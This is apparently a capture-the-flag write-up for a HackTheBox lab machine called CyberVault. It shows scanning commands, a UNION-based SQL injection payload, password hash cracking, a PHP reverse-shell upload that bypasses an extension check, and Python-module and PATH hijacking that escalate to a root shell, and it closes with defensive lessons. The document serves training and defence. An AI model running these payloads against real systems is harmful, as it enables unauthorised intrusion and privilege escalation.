---
title: "HackTheBox — CyberVault Writeup"
date: "2026-02-10"
tags: ["htb", "web", "sqli", "privesc"]
summary: "Complete walkthrough of the CyberVault machine on HackTheBox, featuring SQL injection, file upload bypass, and Linux privilege escalation."
difficulty: "hard"
platform: "HackTheBox"
---

## Machine Info

| Field | Details |
|-------|---------|
| **Name** | CyberVault |
| **OS** | Linux |
| **Difficulty** | Hard |
| **Points** | 40 |
| **Release Date** | 2026-01-20 |

## Enumeration

### Nmap Scan

```bash
$ nmap -sCV -p- 10.10.10.42 -oA cybervault
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1
80/tcp   open  http    nginx 1.18
443/tcp  open  https   nginx 1.18
3306/tcp open  mysql   MySQL 8.0.32
```

### Web Enumeration

The web application is a file vault with authentication:

```bash
$ ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
    -u https://10.10.10.42/FUZZ -mc 200,301,302
# Found: /login, /register, /vault, /api, /uploads
```

## Initial Foothold (SQL Injection)

### Discovery

The login form is vulnerable to SQL injection:

```bash
$ sqlmap -u "https://10.10.10.42/api/login" \
    --data="username=admin&password=test" \
    --level=3 --risk=2 -p username
```

### Exploitation

```sql
-- Extract admin credentials
' UNION SELECT username,password FROM users WHERE role='admin'-- -
```

Retrieved credentials: `admin:$2b$12$K8xH3...` (bcrypt hash)

### Hash Cracking

```bash
$ hashcat -m 3200 hash.txt /usr/share/wordlists/rockyou.txt
# Result: admin:SecureVault2025!
```

## Lateral Movement

After logging in as admin, the file upload feature allows arbitrary file uploads with a bypass:

```bash
# Upload PHP reverse shell with double extension
$ curl -F "file=@shell.php.png" \
    -H "Cookie: session=..." \
    https://10.10.10.42/api/upload

# Trigger execution
$ curl https://10.10.10.42/uploads/shell.php.png
```

## Privilege Escalation

### Enumeration

```bash
www-data@cybervault:~$ sudo -l
User www-data may run the following commands:
    (vault) NOPASSWD: /usr/bin/python3 /opt/backup.py
```

### Exploitation

The backup script imports a module from a writable directory:

```bash
www-data@cybervault:~$ ls -la /opt/modules/
drwxrwxr-x 2 vault vault 4096 Jan 20 utils

# Python library hijacking
www-data@cybervault:~$ echo 'import os; os.system("/bin/bash")' > /opt/modules/utils.py
www-data@cybervault:~$ sudo -u vault /usr/bin/python3 /opt/backup.py

vault@cybervault:~$ cat /home/vault/user.txt
H4SS{xxxxxxxxxxxxxxxxxxxxxxx}
```

### Root

```bash
vault@cybervault:~$ find / -perm -4000 2>/dev/null
/usr/local/bin/vault-backup  # Custom SUID binary

vault@cybervault:~$ strings /usr/local/bin/vault-backup
# Calls system("tar czf ...") without full path!

vault@cybervault:~$ export PATH=/tmp:$PATH
vault@cybervault:~$ echo '/bin/bash -p' > /tmp/tar && chmod +x /tmp/tar
vault@cybervault:~$ /usr/local/bin/vault-backup

root@cybervault:~# cat /root/root.txt
H4SS{xxxxxxxxxxxxxxxxxxxxxxx}
```

## Lessons Learned

1. **SQL injection** is still prevalent — always use parameterized queries
2. **File upload** restrictions must validate content, not just extensions
3. **Python path hijacking** is a common privesc vector when scripts run with elevated privileges
4. **SUID binaries** calling system commands without full paths are easy to exploit
